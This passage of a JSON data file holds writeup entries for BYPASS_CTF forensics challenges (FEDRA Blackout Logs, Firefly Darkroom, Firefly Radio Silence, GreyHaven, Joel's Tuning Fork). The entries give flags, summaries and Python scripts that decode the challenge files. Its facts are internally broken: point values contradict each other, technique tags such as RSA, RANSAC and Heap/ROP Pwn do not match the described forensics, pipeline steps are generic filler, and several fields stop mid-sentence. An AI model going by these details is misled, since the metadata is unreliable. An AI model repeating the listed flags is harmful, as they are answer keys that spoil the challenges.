        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify FEDRA Blackout Logs"
      }
    ],
    "markdown": "# FEDRA Blackout Logs\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn\n\n## Objective\n> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2. `BLKT2` sector log: 2,076 big-endian 512-byte sectors containing `CLK2` clock-sync records, `HIX2` hash-chained headers, `PLF2` split/XOR-masked payload fragments across two storage media, and 435 `PLX4` transport sectors. Recovering the two clock offsets and walking th\n\n## Key Steps\n1. 1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`\n2. Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi\n3. Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut\n4. C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.\n\n## Solve Script / Commands\n```python\nimport struct, zlib, hashlib, json\nfrom collections import defaultdict\n\nARCHIVE_PATH = \"/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin\"\nDISPATCH = \"DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180\"\n\ndef load_parts():\n    data = open(ARCHIVE_PATH, \"rb\").read()\n    parts = defaultdict(dict)\n    for i in range(len(data)//512):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b\"PLX4\":\n            continue\n        seq, part, total, sz = struct.unpack(\">HHHH\", sec[4:12])\n        payload = sec[12:12+sz]\n        stored_crc, = struct.unpack(\">I\", sec[12+sz:16+sz])\n        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:\n            continue\n        parts[seq][part] = (total, payload)\n    return parts\n\nPARTS = load_parts()\n\ndef decrypt_seq(seq, prev_str):\n    p = PARTS[seq]\n    total = next(iter(p.values()))[0]\n    blob = b\"\".join(p[k][1] for k in range(total))\n    key = hashlib.shake_256(b\"BA\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(blob))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))\n\ndef unpack_plr4(raw):\n    if not raw.startswith(b\"PLR4\"):\n        return None\n    pos = 4\n    records = []\n    while pos < len(raw):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_c17y_n3v3r_w0k3}\n```\n\n## Takeaway\n- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.\n"
  },
  {
    "id": "forensics-firefly-darkroom-forensics-150-pts-author-jesuskixd",
    "slug": "firefly-darkroom-forensics-150-pts-author-jesuskixd",
    "title": "Firefly Darkroom (Forensics, 150 pts, Author: jesuskixd)",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "LSB / Stego"
    ],
    "summary": "Approach-First Image & Cryptographic Forensics: SNTRAIL1 23×23 Panel Alignment, BMF3 Blue-Channel Calibration & 19-Packet SHAKE256 Chain",
    "objective": "Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details. An approach-first forensic workflow separates container/trailer triage from pixel-level alignment, uncovering three nested layers: (1) a Stage 1 SNTRAIL1 trailer containing 12 paired 23×23 panels that decrypt and inflate an embedded inner BMP (SHA-256 verified); (2) a Stage 2 BMF3 trailer in the decrypted BMP yielding a 456-bit dispatch anchor (CRC32 verified); and (3) a 19-packet SHAKE256('SN') chain spanning 18 puzzle packets (36 sub-challenges) that unlocks Packet 19 and the final flag.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation",
      "Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.",
      "Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans."
    ],
    "codeSnippet": "",
    "takeaway": "Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.\nAnchor-Based Exposure Registration: Anchor pixels in paired exposures allow exact algebraic inversion of D4 orientation, cyclic shifts, channel permutations, and mod-256 offsets.\nIntegrity Gates Save Time: Intermediate integrity gates (SHA-256 on inner BMP, CRC32 on 456-bit dispatch) provide immediate pass/fail confirmation before entering a 19-packet chain.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Darkroom (Forensics, 150 pts, Author: jesuskixd)"
      }
    ],
    "markdown": "# Firefly Darkroom (Forensics, 150 pts, Author: jesuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, Reed-Solomon / ECC, LSB / Stego\n\n## Objective\nFirefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details. An approach-first forensic workflow separates container/trailer triage from pixel-level alignment, uncovering three nested layers: (1) a Stage 1 SNTRAIL1 trailer containing 12 paired 23×23 panels that decrypt and inflate an embedded inner BMP (SHA-256 verified); (2) a Stage 2 BMF3 trailer in the decrypted BMP yielding a 456-bit dispatch anchor (CRC32 verified); and (3) a 19-packet SHAKE256('SN') chain spanning 18 puzzle packets (36 sub-challenges) that unlocks Packet 19 and the final flag.\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Key Steps\n1. Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation\n2. Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\n4. Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.\n\n## Verified Flag\n```text\nBYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}\n```\n\n## Takeaway\nTrailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.\nAnchor-Based Exposure Registration: Anchor pixels in paired exposures allow exact algebraic inversion of D4 orientation, cyclic shifts, channel permutations, and mod-256 offsets.\nIntegrity Gates Save Time: Intermediate integrity gates (SHA-256 on inner BMP, CRC32 on 456-bit dispatch) provide immediate pass/fail confirmation before entering a 19-packet chain.\n"
  },
  {
    "id": "forensics-firefly-radio-silence",
    "slug": "firefly-radio-silence",
    "title": "Firefly Radio Silence",
    "category": "Forensics",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "DSP / Audio"
    ],
    "summary": "Multi-Layer RF/Audio Forensics: Stereo Unmixing, Multi-Modulation Demodulation, Differential DTMF, Hamming(7,4) & 17-Block nARC Chain",
    "objective": "Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation bursts spanning eight physical-layer schemes that assemble a 96-byte hex key token; (3) a SHA-256-verified inner WAV containing differential (L−R) DTMF tones stretched by a 41/40 clock skew, interleaved into 8 alternating-duration Hamming(7,4) packets with two decoy segments; and (4) a 17-block low-nibble-packed nARC archive unlocked sequentially via SHAKE256(\"QB\" || seq || answers).",
    "triage": "Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B). Additionally, D:\\CTF\\BypassCTF\\silence_of_fireflies\\ contains The_Silence_of_Fireflies.zip with Transmission_01.wav, Transmission_02.wav, and Transmission_03.wav (467,084 B each) and rendered spectrogram PNGs.\nObserved local RIFF inspection on Nocturne_Relay (1).wav (sibling nARC/nrly/nIDX format):",
    "approach": "4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation\nThe outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.\nGuided by bCFG, the unmixed stream contains 16 sequential modulation bursts, each mapped through an affine transform before encoding into a 96-byte hexadecimal key token. Eight distinct modulation schemes appear across the 16 bursts:",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct enc",
      "Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF",
      "Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation",
      "Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots are intentionally omitted rather t",
      "Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing."
    ],
    "codeSnippet": "",
    "takeaway": "RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.\nCovert Channel Telemetry: Monitor differential (L−R) channels and low-nibble LSB planes for non-Gaussian variance or structured symbol timing.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Radio Silence"
      }
    ],
    "markdown": "# Firefly Radio Silence\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, DSP / Audio\n\n## Objective\nFirefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation bursts spanning eight physical-layer schemes that assemble a 96-byte hex key token; (3) a SHA-256-verified inner WAV containing differential (L−R) DTMF tones stretched by a 41/40 clock skew, interleaved into 8 alternating-duration Hamming(7,4) packets with two decoy segments; and (4) a 17-block low-nibble-packed nARC archive unlocked sequentially via SHAKE256(\"QB\" || seq || answers).\n\n## Triage & Recon\nInitial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B). Additionally, D:\\CTF\\BypassCTF\\silence_of_fireflies\\ contains The_Silence_of_Fireflies.zip with Transmission_01.wav, Transmission_02.wav, and Transmission_03.wav (467,084 B each) and rendered spectrogram PNGs.\nObserved local RIFF inspection on Nocturne_Relay (1).wav (sibling nARC/nrly/nIDX format):\n\n## Core Approach\n4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation\nThe outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.\nGuided by bCFG, the unmixed stream contains 16 sequential modulation bursts, each mapped through an affine transform before encoding into a 96-byte hexadecimal key token. Eight distinct modulation schemes appear across the 16 bursts:\n\n## Key Steps\n1. Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct enc\n2. Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF\n3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation\n4. Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots are intentionally omitted rather t\n5. Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}\n```\n\n## Takeaway\nRIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.\nCovert Channel Telemetry: Monitor differential (L−R) channels and low-nibble LSB planes for non-Gaussian variance or structured symbol timing.\n"
  },
  {
    "id": "forensics-greyhaven-the-last-evacuation-forensics-150-pts-author-4nsh-007",
    "slug": "greyhaven-the-last-evacuation-forensics-150-pts-author-4nsh-007",
    "title": "GreyHaven: The Last Evacuation (Forensics, 150 pts, Author: 4NSH-007)",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}",
    "techniques": [
      "RANSAC",
      "PCAP / Network",
      "SQLite Forensics",
      "SQLi / Web"
    ],
    "summary": "Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification",
    "objective": "GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.\nRather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:\n1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.",
    "triage": "Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt. Checking all 558 files against SHA256SUMS.txt confirms 557 exact matches; only README.md mismatches (expected documentation/manifest update), establishing that all forensic evidence files are intact.",
    "approach": "GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.\nRather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:\n1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.\n2. Invariant Filtering: Enforce every state, role, seal, hash, and timestamp invariant at each hop (01 -> 13).",
    "keySteps": [
      "Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG ",
      "Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closur",
      "Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run",
      "Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:",
      "Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture)."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RANSAC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "PCAP / Network",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify GreyHaven: The Last Evacuation (Forensics, 150 pts, Author: 4NSH-007)"
      }
    ],
    "markdown": "# GreyHaven: The Last Evacuation (Forensics, 150 pts, Author: 4NSH-007)\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** RANSAC, PCAP / Network, SQLite Forensics, SQLi / Web\n\n## Objective\nGreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.\nRather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:\n1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.\n\n## Triage & Recon\nExtracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt. Checking all 558 files against SHA256SUMS.txt confirms 557 exact matches; only README.md mismatches (expected documentation/manifest update), establishing that all forensic evidence files are intact.\n\n## Core Approach\nGreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.\nRather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:\n1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.\n2. Invariant Filtering: Enforce every state, role, seal, hash, and timestamp invariant at each hop (01 -> 13).\n\n## Key Steps\n1. Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG \n2. Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closur\n3. Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run\n4. Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:\n5. Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).\n\n## Verified Flag\n```text\nBYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "forensics-joel-s-tuning-fork",
    "slug": "joel-s-tuning-fork",
    "title": "Joel's Tuning Fork",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{qu137_57r1n95_571ll_51n9}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "RANSAC",
      "VCD / Logic Trace"
    ],
    "summary": "Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar c",
    "objective": "Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected. Provided Resources: - Uploaded audio file: `uploaded_media_1798320723993.wav` (397,358 bytes; original challenge filename unavailable in conversation)",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte lowercase-hex native token. 2. Chained sealed notebook: Use the native token to unlock Page 1 of a 19-page HMAC-SHA256 + zlib-sealed notebook embedded in `qCFG`. Each page contains a self-contained signal proces",
    "keySteps": [
      "Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un",
      "Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag",
      "C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, zlib, struct, wave\nimport numpy as np\n\nWAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'\nTOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'\n\ndef load_cfg():\n    raw = open(WAV_PATH, 'rb').read()\n    return json.loads(raw[26260:26260+371097])\n\ndef decrypt_page(cfg, page_num, prev_answer):\n    salt = bytes.fromhex(cfg['notebook']['salt'])\n    page = cfg['notebook']['pages'][page_num - 1]\n    assert page['number'] == page_num\n    ct = base64.b64decode(page['body'])\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        msg = struct.pack('>HI', page_num, counter)\n        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())\n        counter += 1\n    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))\n    pt = zlib.decompress(z)\n    hval = hashlib.sha256(pt).hexdigest()\n    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'\n    return pt.decode('utf-8')",
    "takeaway": "The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but is not attached to this conversation or present in `.user_uploaded/`. 2. Official Challenge Category: Not specified in the original challenge prompt for `Joel's Tuning Fork` (marked provisionally as Forensics / Signal Processing / Misc). 3. Original Challenge Filename: Stored locally as `uploaded_media_1798320723993.wav`; the original scoreboard download filename is unavailable. 4. Full Printed Output for Page 15: The 920-byte canonical answer for ",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Joel's Tuning Fork"
      }
    ],
    "markdown": "# Joel's Tuning Fork\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, VCD / Logic Trace\n\n## Objective\nPoints: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected. Provided Resources: - Uploaded audio file: `uploaded_media_1798320723993.wav` (397,358 bytes; original challenge filename unavailable in conversation)\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte lowercase-hex native token. 2. Chained sealed notebook: Use the native token to unlock Page 1 of a 19-page HMAC-SHA256 + zlib-sealed notebook embedded in `qCFG`. Each page contains a self-contained signal proces\n\n## Key Steps\n1. Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un\n2. Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag\n3. C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. 